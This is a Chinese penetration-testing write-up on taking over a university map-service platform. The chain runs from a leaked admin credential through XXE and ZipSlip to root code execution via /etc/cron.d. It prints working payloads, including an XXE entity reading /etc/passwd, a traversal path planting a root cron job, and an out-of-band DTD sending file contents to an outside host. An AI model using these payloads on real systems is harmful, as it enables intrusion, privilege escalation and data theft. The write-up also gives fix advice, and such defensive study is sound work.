#  从资产踩点到 root RCE 一次 xx平台的完整打点思路分享  
jins
                    jins  三垣网安   2026-11-28 16:02  
  
READING  
  
  
一、  
资产测绘：站点是怎么被找到的  
  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKC1dbj3kWkW01L8d7ic5jcgXWhOxMgBxwKWENdfmBKJBnCF8Nge6Neuh46j5U8szQ5gbgmcNT34PhIhzhyDtHUCj8REJgJJia8c/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLiaVzaAoicxDjx753zMzqZSprYrQqr3wjzyArDibxYeicIDf13791bp8QnBYJsYndgbL3GebaLE86jb2HX69TVJ9ibTHH428mp10H8/640?wx_fmt=png&from=appmsg "")  
  
       打点第一步不是看站，而是画资产面。高校类目标的思路：  
  
1. 主站 → 子域枚举：从主站域名出发，对子域做爆破 + 备案/证书透明度反查，收出一批业务系统子域  
  
2. 指纹筛选：子域批量探活 + 指纹识别，重点筛"低出镜率、功能重"的系统——门户、教务这些常年被轮，而 数据可视化、内部业务中台 这类往往防护粗糙  
  
3. 锁定目标：一个 xx地图服务平台进入视野。这类系统的特点是：后台功能多（上传/解析/渲染），而且地图数据解析历来是重灾区  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJn3GXoIQFF7vPFfflBzKlJ4Lq7tyxnLqPIYkibibpJwe4a1UuGFKfM04v49NNoibLK6F3ldDDicvWbAOibY1gJJgxffMJ87G2OSTkY/640?wx_fmt=png&from=appmsg "")  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJyibaS4vhRyot24rC6gibmiaZMh26Mm5icduKRBGA9jTXZGU93FHLMLHWUJLppM2jwSuQSWuxyIeLCdhMF7dBt7MC7yNMiaTDrR84M/640?wx_fmt=png&from=appmsg "")  
  
READING  
  
  
二、功能踩点：登录态卡住了大多数人  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGI8kLjLtjp8l4t96e7rNlLp1h16wQWI1iaKmEJRYTxmsS0NLMn7ArWjJhzCZunVO2CgKRrC0ibRLaGA2j5KLI031rzOf1Y6JTfzQ/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGKU020k1ZqbO7AdFDaRRCmsLXBAgoibAGJ6UiaTVt6BSQP2c1omPCff7ya2iaupKx3kCeUiaYJQ5a1B470zKvd0rAOf8OOfyHw3qMY/640?wx_fmt=png&from=appmsg "")  
  
      踩点时发现：系统大部分功能都需要登录态，后台接口没凭据就是一堵墙。很多人到这里就直接放弃了——换个站继续。但有些防护薄弱的高价值功能，偏偏就躲在登录后面。  
  
这个阶段没有硬闯，先翻登录前能拿到的信息：  
  
• 先摸未鉴权面：对前端加载的所有 XHR 逐个翻响应体，确认哪些接口匿名可读。这个步骤很枯燥，但不少高危漏洞的线索就是从这里翻出来的。  
  
• 收获：一个前端配置读取类接口（POST /center/store/batch/query）匿名可读，返回的业务配置里直接塞着后台的管理凭据（放在 Authorization: Basic 请求头里）——后面测到的几个管理接口，都能用这份凭据访问。一次匿名 HTTP 请求 = 管理凭据到手，没有登录、没有爆破。  
  
就是下图这个 map_token，混在一堆业务配置里，不仔细翻还真容易漏掉。  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLAeokR1w6cibIEaRHSQvP4zibhicOpfvVoMTSvG4ZmAsfX1AyebhL1NmViaWzlvicmj4zTBoiaMzaqoZGmdmeAdAlE9SlqZic9YKpwvI/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLOlETsP0NqzSJXRf4mmWvN7RZJhvayvVibsDWHRp9Trt9jcNAW6xrUwwhvaJBwJjc9EaXrbiaOuWygAqSfic2jqymmBGvbGfkySI/640?wx_fmt=png&from=appmsg "")  
  
  
READING  
  
  
三、功能踩点：登录态内的功能面  
  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGIexXPFzxdEXZNApZdJnic60Kl5YNKxcjNibhvp262nF0TWx2K10s24dQ5NSX8FcfOibc9yFEFEIzMadAswsR7DrSAX05icKqzprAU/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGI4JEyYHFAea6NGUvcNZ6Zbr944Qrh0CB2wd3BXpyP10fNsZ9lEKWNcKHOaXoMaEaice5D8xw77j21DcXiba31yC3wEso9wOTeJM/640?wx_fmt=png&from=appmsg "")  
  
凭据到手，那堵登录态墙等于不存在了。但进去不是乱逛的，思路还是那几条：  
  
1. 首先翻有没有上传口子  
  
2. 再看接口鉴权有没有松的  
  
3. 参数上顺手摸一摸有没有 SQL 注入的口子  
  
翻了一圈，最后盯上了这两个功能：  
  
• 地图瓦片包上传——可以上传压缩包，服务端会解压  
  
• 演示文件导入——导入的是 XML 文件，服务端会解析  
  
压缩包传上去还要在服务端解压，先想到的就是解压路径有没有限制，会不会有 ZipSlip 路径穿越；XML 导入这边，则留意一下有没有 XXE。  
  
这次先看上传解压这边。对应的接口也翻出来了：  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGJn9mia2g8f3CQwwZWv6oVqXcRCKwSEnwibe9V7WBnAJrS1yeEfKQaCuGKEBdvB6G8HXYMU98jibgwuonSVOSdBwy09z9pO7FVvVE/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGIvLI8fnrGibY7SVJH5sH9IPjVLIz3z9rARGxbJvc3tib9Cq4iclz8OmDm4AafZO0VXOh3IXEVjesnPHDAJvjuIOibnsSlu6GlgtTA/640?wx_fmt=png&from=appmsg "")  
  
READING  
  
  
四、插一句：遇到拦截怎么办  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJ99iaXBfpzXcibCF4UfpHfvomwlNAKjtJR4YCiaCKibwrS6KgFzMJDbT09jLyJckiaROicZpA1uL54UDRL3UQuVyjkQ7jgZFUHiclu4U/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLQRLZFFfLwuGubdxerfhAX3aW4eSIsN0UxibntszqQTmfSPyv9UIzkaRXfFrDBvm2orCnicxCUDI9y9ZHG2QN8n7tZSmxwl9cy0/640?wx_fmt=png&from=appmsg "")  
  
       1、接口找到了，接下来就是验证前面的想法。这里先插一句：平时测试如果遇到拦截，先别急着认定是 WAF。  
  
先看正常业务请求能不能通过，再对照具体的返回内容。登录态过期、参数错误、文件大小超限，都可能让请求失败，光看 400、403 分不清楚。  
  
       2、怀疑是安全策略拦截，就把请求、响应和时间记下来，能查日志就对照日志，拿不准就跟维护方核实。这块先不往深了说，接着看 XML 导入的响应。  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGJUZwS5EnVxQgLibiapQicOYTfzzicia7pTN98tSWLvvXzwSDnQD4Xv5LXsudxFAH8t181yjogicUoOqNx7iaKTzWp6eWADeb4sDsFciaA/640?wx_fmt=png&from=appmsg "")  
  
READING  
  
  
五、文件验证：error-based XXE oracle  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGIYib2DX97tf4A4RiaKcrT2JPCvFg94L1dte0ELM52JSNXYAB736IoHyRQOL1MXSOahRaT7DB0KB6OQyhe4xm2LI5V43GicwCsaGc/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGL8Ikzrx8Z9PNX7uvPdxpFLj9bD0OqW9k2KqfWcPD43LsicMqlAO9keia8kAZpGAib2oYdiafCFAJdf20BM8AfIW3YY6IBw3qNYV9Y/640?wx_fmt=png&from=appmsg "")  
  
       这时候就有人问了：光上传？？？又没有回显，你咋知道成功了，万一只是接口报了个成功呢？好问题，所以前面的 XML 导入功能就有用了。有 XML 解析，就看看外部实体到底开没开。那还说啥了，直接开测。  
  
对 XML 导入接口做 XXE 探测，确认外部实体解析生效——上传要真能落盘才算数，不然全是嘴炮。  
  
      可是一试发现，该接口不直接回显文件内容，成功响应里的 properties 也是空的，这不就拉闸了？  
  
       再对比几次返回，发现还有点区别：访问不存在的文件时，接口会明确报 No such file or directory。内容虽然没拿到，但这个差异能帮着判断文件是否存在。几种返回放在一起看：  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGIxKCwwGHweFib3XCGflh6psqVzcZicAVIzfw456jYLWHqepmTrJjKMngJoMg4JyUPIQQaBaJztfPS8h4FumGgKWnddW0jnJwh9M/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGIzmZVWMPO6GacC75ZIhAYw1KMSYsibyOms4skicUwpznNSl3YwfLYQBvdChOA4Zcdf9GiaC6G8lSAWFVDScp9PLUzuesN91PS0aU/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGIx3nP4QZLNsEicDn4J7lE81l5TJMUNB8ERIO66MicsgCib1KO0yw7K6NjAEJibnHLUh4unOkicN98Q6RpuC7xBdbJbe4wubMG4Jpp8/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKoLPwGyz7KMLPnEvSiaiaG5U1D9Wk432a5AWyicjSUPTS5Zp5X3B4wGiaoWVBeJCHS6eWy6dCr2Zv6uSPStwgAsqWAH0oUoicZic3Qc/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGKVZ7vDvrIYSWhesZ6dibBlUDMCjykyibsicw160w4jIUKZhlWSxL4rbTR8WWdPDFsWpSicUia8icv3ictexfcnCucZftrW6UyVrLOYRo/640?wx_fmt=png&from=appmsg "")  
  
      上面是几次测试的返回。测试用的 XML 也贴一下，下面这段引用的是 /etc/passwd，对应响应就在代码后面：  
  
<?xml version="1.0"?>  
  
  
<!DOCTYPE present [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>  
  
  
<present><name>&xxe;</name></present>  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGIpVosTjgvrYkRjjgB8HkA5x1Gk9IvCRhYGzfBbiagupmIO8qvNLkYpKicIHZmcOlXxtlXUeAz0JPOLCOzm6Dd49Gyar0TQhO0eQ/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGI4RgVwv9hFDGxicMFmjJ4L9icwIxMRpYnOicicGf7R5dw8EePXq5WkxXJU7ZwZ75GN8aSibNwFbpuUQI8cslYGsuPyrNUgkSPuJJBk/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLVCMqLQWUQwBXhicJU4e6vMS13Bmd1zribYquyJvG6ib2gE82PHmjm3uQHTEJFDtA40CPAK4dZ0OWCQz9akniaswbicErBXpic9dSbA/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGLBBWK0nkNibDKLUE45ficccOwW2Cj0IVp2qjuSVooJLUsyRhicfHQ7ZLbZq8hhe2ULFTsIUwhGiaziaARMbnp6rwb16KPMe8lWB7os/640?wx_fmt=png&from=appmsg "")  
  
       到这里，拿到的是响应差异，还没拿到文件内容。不过，用来判断候选位置有没有文件，已经能帮上忙了。至于内容能不能拿到，后面接着看  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGJCicESe0zyG8O35zfotQJRBchyeTkF4xZSZpnACfUYBJBrN3ODpffRsPmb2NUMHl9SEf7nsaviaeTykLPRO82yibTtbBD5J8Gla8/640?wx_fmt=png&from=appmsg "")  
  
READING  
  
  
六、RCE 链子：ZipSlip 穿越 → cron root 执行  
  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGIwjbuicdKSZKtNVYCiacFHuMmlzGORUXpuOUz56CjWk7oIUOIsdlVYcwLGibERuIAIsrcLgibuLaZDL3UGSoKJEf8ZwZzqk7e3VmY/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKob4T60w94hszqjQibNhEHNVYa7ryMJ68fGicMIDQAprDvYAWhZ8jET2dDK0ibNzYTOc6ENRiaA6wZ0jqJE3MyubPo9dC77vwhiaDk/640?wx_fmt=png&from=appmsg "")  
  
      上传入口找到了，文件在不在也有办法判断了。接下来先看解压出来的文件会落在哪，能不能执行，等确认写进去再说。  
  
  
**6.1 ZipSlip 落点探测**  
  
这次对 zip 条目里的 ../ 做了 1~7 层测试，再检查两个候选位置有没有文件，结果如下：  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKVOvx8kbkNEe29d00ldod6iaNtspibiccJfibABJtEfuHjWJ7LHhReRxnCeENBbHibsK972NLjloo7Q5EGYU6NiaO1MTtkKoCanicz0Q/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGKbgzr0Cmtx1WtsEsxicF4S4Kr45N4boW2icdQdOS5AwcS9RcHtqZzDa74rkhFFYia9kCSPjZX3WDA3UyLGQ6lz1L3238NYDryicz0/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGIdvFia840WCfaCvsicJvfGNILDwvvP3V24PGqodosWQ3XAiaQ1ia0xF4RaSCEzWf5XagTKBCtvg8CDKQxbLp5nDFSwcoO3t9ib84ibs/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLfp4M6shLlRork18GJicUNIicqrHGTLhqJjhKx2U4nWYXCkqrdPZssTibgbdgeLvgBCGwBG9nQQ3V83uHx7YlDAhM4esz4XgGnJA/640?wx_fmt=png&from=appmsg "")  
  
表里的 200 是成功响应，400 对应明确的 No such file or directory 报错。这里要连着响应内容看，不能把所有 400 都当成文件不存在。  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJDrb4MrPiaYZI40l5KiaUjANh4Whict9gOr3RibvFrTWNIxnnu7h7HjibZUCY8k8ynmwI6CWN1ic4vqVKd0UxUCEdjasia1T6o64HgW4/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJf9OWBSKS4rHiaPywBEOOW6jialPUPz2OKcIDjhDJibiaIhoGulibXlWNLic1vQLrSFctEOuH48vFVs9UVUVPso7g8lc8gwZHicd6L08/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLPBda56KZeXrqlBianrsxS4PmU7DAq9EOtzRBGysKJ5Tc4ibZTF3K8VCzQqClaiaGRrwOW7hXQD43AahFJtpJGAOP9PAgIP6XTU0/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKhQGcP7b5JJpJq46CJ5q3oDLnOeVXCjBrAiaFEFVfcG2qMeK06Sl7hujZl3bhW6uQqCBsTicEHl0e9H6iaMLvd7tZGhicYvZ2pQY0/640?wx_fmt=png&from=appmsg "")  
  
这里有几个坑：  
  
1、5 层命中 /home/tmp/，6、7 层命中 /tmp/；1~4 层只是在这两个候选位置没找到文件，还不能直接说是父目录不存在、写入失败  
  
2、mid-path 穿越（a/../../../etc/x）在 create 阶段就被 400，前缀式穿越可行  
  
3、这里先别把“能写”和“服务进程是 root”画等号。接下来验证 /etc/cron.d/ 这个落点，最后再看任务的实际执行身份  
  
  
**6.2 cron 计划任务写入**  
  
../../../../../../etc/cron.d/pwnw_xxx  →  * * * * * root id > /tmp/pwnw_xxx  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGJC36mQeuUrLOicgczgmhE0r9vjr3VeADxO0H5gfj93P5XKNSr1MnsY2nAp8Jib7XE1m1zfia5IOe4f2vgEgyNnw6sgnqmDoDFKws/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLRQGl3ibicfSiacFwFke3JicJDeoqHwKiaG2QoKDYNLpLt7iamfEOYL9ys32h4oCn1ZFia4WOndBtFODO9LeNibiavoowHy4s0MqA4erA0/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKs9zibS5qH8zibaxqobryDdCNKzHh7VcKJYibaRG37pbhdJHKhT0akvylohcQ1WyVMa5RwrlbzsMKG3hc9AbMicpddyxwvmffVoy4/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKAic09SKk1dPQdF5vibXagN79btRWL0YGRxPGgonDtibyiaZjJ1Q68icDas2QQWXkPMeIzgu6lRqUEIhPZPh6nh1Vdx0aicFe5aBUV8/640?wx_fmt=png&from=appmsg "")  
  
cron 条目里的 % 有特殊含义，不能直接当普通字符看。这次命令输出重定向到文件，不做复杂嵌套。  
  
  
**6.3 闭环验证a**  
  
1. 写：zip 上传 + unzip → cron 文件落盘  
  
2. 验：通过 XXE 响应差异检查 /etc/cron.d/pwnw_xxx 是否存在，先确认落盘  
  
3. 等：等待 crond 调度，再检查结果文件 /tmp/pwnw_xxx  
  
4. 读：结果文件从不存在变为存在；后续错误响应里出现了 uid=0，带外日志也收到了结果，见下面两张图  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGKh2dRvanMerYXKeCiaMEgWTLicFa7NF0jnNsXRCyjXGJtnf6aib8k4Lj1QogspCFgVMGpI7wdOHG3xDLVgsLaoIDEtHgV6L7dTok/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJibcepw4vMJ9oVCiahicpEc5jwwr61eytBRhnvOtiaPibF6neUyCiaKcicTZLKORUGljLPEtSePeIwEMwbVOPVjDoBAses4YjReLQ7zI/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJ4Ow5fCjudQ9ibUicftEdqO7vfnKQaXSrKvpLCueyEDhb7lgy87TrrnVuB9PWKiaWy6wVE1FAqO90oI5gYZxmX9hNs59JpEZpAsE/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGIUiaKPmCeC66UzQTt2mH1b473SgHVUCWA8NwaolzrGiaQhVPXupweVJSibNwtzO7MvyaicrE1DkA696jdmAULibeRicHn4mdmicMvYI0/640?wx_fmt=png&from=appmsg "")  
  
**6.4 OOB 实时带外取证**  
  
     在 VPS 起极简 HTTP 服务：/dtd 返回 DTD，其余路径记日志。用参数实体嵌套把本地文件内容拼进外带 URL：  
  
<!ENTITY % file SYSTEM "file:///tmp/pwnw_xxx">  
  
  
<!ENTITY % eval "<!ENTITY % send SYSTEM 'http://v.v.v.v:18080/leakid?d=%file;'>">  
  
  
%eval;  
  
  
%send;  
  
目标侧用一个普通 XXE 包加载远程 DTD 即触发。VPS 日志收到：  
  
/leakid?d=uid=0(root)%20...%20context=system_u:system_r:system_cronjob_t:s0-s0:c0.c1023  
  
结果里能看到 uid=0，SELinux context 也带着 system_cronjob_t，和前面的计划任务执行对上了。  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGL6Vvq9aAAqAJSAjDicRVxIry7JdrjTZow2x3yZjrlWr1yBreOhsx9icQibfmu84gUY9AoDWiaekyeQiajwvhscicsOrB5ncsyCna3JI/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGLIjkzkexTx5auYe13Dibkw5n6m73Vq5pHDDCBVbIU69cJJCutLjzdYaS4LcBrmUB81JFhGRsx23W9Bv8icIJ6EEHLzYhHEB4mE8/640?wx_fmt=png&from=appmsg "")  
  
READING  
  
  
七、全链路复盘  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGJjibcl3UiaCe0LVFynF0ns3TcuxTJ1gN78FEToU3gWuYjnL1kvqPAeEGLgWWccukbS1Zg1tYZuMJq39Aiao3Amk9WTCbTEH6O99o/640?wx_fmt=png&from=appmsg "")  
  
READING  
  
  
**八、几点经验**  
  
1. 登录态墙别绕道走：看到"需要登录"先别急着换站，有些高危功能就藏在墙后。先翻前端 XHR 响应体找泄露的凭据，很多"钥匙"就躺在匿名可读的配置接口里  
  
2. 打点顺序：资产面 → 功能面 → 漏洞验证；遇到拦截先看具体响应，不急着下结论  
  
3. 别只盯状态码：业务报错和安全拦截都可能表现为请求失败，结合返回内容和日志判断  
  
4. 报错差异即信道：不回显 ≠ 没线索，这次就是靠具体报错把文件是否落盘对上的  
  
5. 穿越层数要实测：这次 5 层命中 /home/tmp/，6、7 层命中 /tmp/。层数跟部署目录有关，别记成通用规律  
  
6. cron 这条路也得看环境：这次最后拿到了 root 执行结果，但“文件能写进去”和“任务已经执行”得分开确认  
  
7. 写读成对 + OOB 收尾：先确认文件有没有落盘，再核对执行结果。这次错误响应和带外日志里都拿到了内容，前后能对上  
  
  
READING  
  
  
**九、修复建议（同样脱敏**  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLRbk1V0IdHyT10ZGM1lKof5jxGppcwWNWeJPlrRP636JTD9VUicpZCb50MDHvU6yY2bpnsicyCPQvRvH94jCia2vqaqwqHrRC1uI/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGLpxpF3OOV00iar6tXIaCuD6lmOdUpyULjMc9kpowY29YBG7vxPqN0ia7OQEQ2057lGVuRf71PJQj39ic5PPlicNtGQufIwz58iczWo/640?wx_fmt=png&from=appmsg "")  
  
1、XML 解析器禁用外部实体与远程 DTD（FEATURE_SECURE_PROCESSING 等）  
  
2、zip 解压前对条目名做 canonical path 归一化，校验必须落在目标目录内  
  
3、 解压服务账号降权（非 root），收紧 /etc/cron.d/ 权限  
  
4、create/unzip 接口增加文件类型白名单与会话鉴权  
  
5、WAF 补齐 multipart 文件体内特征检测与出站异常流量监测  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGIcNLiaFtrDpCawR3uoetHyU2fHORE8ROpuxbvrodcgouTf0cdN3ue2yHPMdFAbaKY2iaGsQZv5KrwDc3Fpc6y0qED1jLaqlQ4lY/640?wx_fmt=png&from=appmsg "")  
  
READING  
  
  
十、总结  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLpT1KQFPC61eicicptHWlfdHicLCpJ19s75FYlVTCFGuklVRIibNDib2sfNcr48Msx4JS9bCtMVicd0qEq14HhmnBo7Xb5aicibzIJkJg/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/SxoDJcKqQGLKMSfibBekCZMv0bofhKrbreBCmfbwydqO2F0vE9icGw6MjhEkrmePTW2znKBONgNmzBaicanx1XSAib1hRsKLeLPk0ktHP1gYm7o/640?wx_fmt=png&from=appmsg "")  
  
      1、这条链路最值得关注的地方，不是某个单一漏洞，而是多个薄弱点叠加后的放大效应：匿名配置接口泄露凭据、后台接口缺少有效鉴权、XML 解析器允许外部实体、压缩包解压未做路径校验，最终让攻击者能够把文件写入 cron 目录并获得 root 执行权。  
  
     2、对测试人员来说，这篇文章最重要的经验是：不要被登录态轻易挡住，也不要只看状态码下结论。报错信息、响应差异、文件落盘情况和带外结果，都可能成为验证漏洞的关键证据。对开发方来说，则应从 XML 安全、压缩包解压鉴权、目录归一化、服务账号降权等方面进行加固。本文仅用于授权环境下的安全测试与技术研究。  
  
![](https://mmbiz.qpic.cn/mmbiz_png/SxoDJcKqQGJ4AdS1gSM7aNzktu7FW3nNUSib755cRoXhtgp3wicibBPiaMKQibcoAOl0HFuH1vTFuNCjYf2Fq0uerT8eAtsBicPH7A3tLj4QibezhY/640?wx_fmt=png&from=appmsg "")  
  
  
  
  
  
搜索三垣网安，学习更多网安技术  
  
期待你的  
  
分享  
  
点赞  
  
在看  
  
#渗透测试 #ZipSlip #XXE #登录态绕过 #RCE  
  
